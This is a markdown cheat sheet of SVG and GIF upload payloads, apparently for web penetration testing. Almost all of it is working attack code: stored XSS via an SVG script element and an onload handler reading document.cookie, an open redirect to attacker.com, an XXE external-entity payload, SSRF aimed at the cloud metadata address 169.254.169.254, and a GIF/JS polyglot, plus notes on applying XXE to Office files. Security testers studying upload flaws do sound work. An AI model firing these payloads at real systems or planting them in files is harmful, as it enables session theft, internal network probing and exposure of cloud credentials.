# SVG/GIF payloads

SVG is XML — every one of these is a distinct finding depending on what the app does with the
uploaded file (renders it inline, serves it standalone, processes it as an image).

## Stored XSS via SVG

```xml
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
<rect width="300" height="100" style="fill:rgb(0,0,255);stroke-width:3;stroke:rgb(0,0,0)" />
<script type="text/javascript">
alert(document.domain);
</script>
</svg>
```

Minimal `onload` variant:
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"/>
```

## Open redirect via SVG

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<svg onload="window.location='https://attacker.com'" xmlns="http://www.w3.org/2000/svg">
  <rect width="300" height="100"/>
</svg>
```

## XXE via SVG

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "http://internal.service/resource"> ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
   <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

## SSRF via SVG image href

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<svg xmlns:svg="http://www.w3.org/2000/svg" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200">
  <image height="200" width="200" xlink:href="http://169.254.169.254/latest/meta-data/" />
</svg>
```

## GIF comment injection (XSS)

```
GIF89a/*<svg/onload=alert(1)>*/=alert(document.domain)//;
```

## Notes

- Whether these fire depends entirely on whether the app serves the SVG inline
  (`Content-Disposition: inline` on the *same* origin) vs. as a forced download or from a
  separate/CDN origin — same-origin serving is required for the XSS/cookie-theft variants to have
  real impact; cross-origin serving neutralizes them (note this when assessing severity).
- For the XLSX/PPTX equivalent of XXE (those formats are ZIP archives containing XML, e.g.
  `sharedStrings.xml`), the same `<!DOCTYPE ... SYSTEM ...>` entity pattern applies once you've
  unzipped, edited, and rezipped the file.
